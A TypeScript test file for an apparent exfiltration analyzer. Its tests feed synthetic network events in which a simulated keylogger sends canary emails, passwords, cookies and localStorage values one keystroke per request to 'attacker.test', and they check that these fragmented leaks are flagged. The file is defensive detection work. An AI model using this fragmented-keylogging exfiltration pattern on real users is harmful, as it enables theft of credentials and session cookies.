/** Fragmented exfiltration: a keylogger sends one key per request, so no single request holds a canary. */
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyze } from '../src/analyzer/score.ts';
import { generateCanaries } from '../src/honey/canary.ts';
import type { NetEvent } from '../src/telemetry/types.ts';

const canaries = generateCanaries();
let id = 1;
const mk = (url: string, body?: unknown, method = 'POST'): NetEvent => ({
  id: id++, t: id * 10, via: 'route', source: 'service_worker', method, url, headers: {},
  body: body === undefined ? undefined : Buffer.from(JSON.stringify(body)), internal: false,
});
const typed = (text: string, shiftNoise = false) => {
  const evs: NetEvent[] = [];
  for (const ch of text) {
    if (shiftNoise && /[A-Z]/.test(ch)) evs.push(mk('https://attacker.test/keylog', { key: 'Shift', url: 'http://bank.honey.test/' }));
    evs.push(mk('https://attacker.test/keylog', { key: ch, url: 'http://bank.honey.test/', timestamp: '2026-11-15T10:00:00Z' }));
  }
  return evs;
};

test('one-key-per-POST keylogger leaking the email canary is MALICIOUS', () => {
  const a = analyze(typed(canaries.email.value), canaries);
  assert.equal(a.verdict, 'MALICIOUS');
  assert.ok(a.leaks.some((l) => l.canaryKind === 'email' && l.encoding[0] === 'fragmented'));
});

test('Shift key events between characters do not hide the canary', () => {
  const a = analyze(typed(canaries.password.value, true), canaries);
  assert.ok(a.leaks.some((l) => l.canaryKind === 'password'));
});

test('one-key-per-GET keylogger (JSON in a query param) is caught too', () => {
  const evs = [...canaries.cookie.value].map((ch) =>
    mk('https://attacker.test/k?data=' + encodeURIComponent(JSON.stringify({ key: ch, url: 'x' })), undefined, 'GET'));
  const a = analyze(evs, canaries);
  assert.ok(a.leaks.some((l) => l.canaryKind === 'cookie'));
});

test('benign: many tiny values that never spell a canary stay SAFE', () => {
  const evs = [...'the quick brown fox jumps over the lazy dog'].map((ch) => mk('https://analytics.test/e', { key: ch }));
  const a = analyze(evs, canaries);
  assert.equal(a.verdict, 'SAFE');
  assert.equal(a.leaks.length, 0);
});

test('fragments to different hosts are not stitched together', () => {
  const evs = [...canaries.localstorage.value].map((ch, i) => mk(i % 2 ? 'https://a.test/k' : 'https://b.test/k', { key: ch }));
  const a = analyze(evs, canaries);
  assert.equal(a.leaks.length, 0);
});
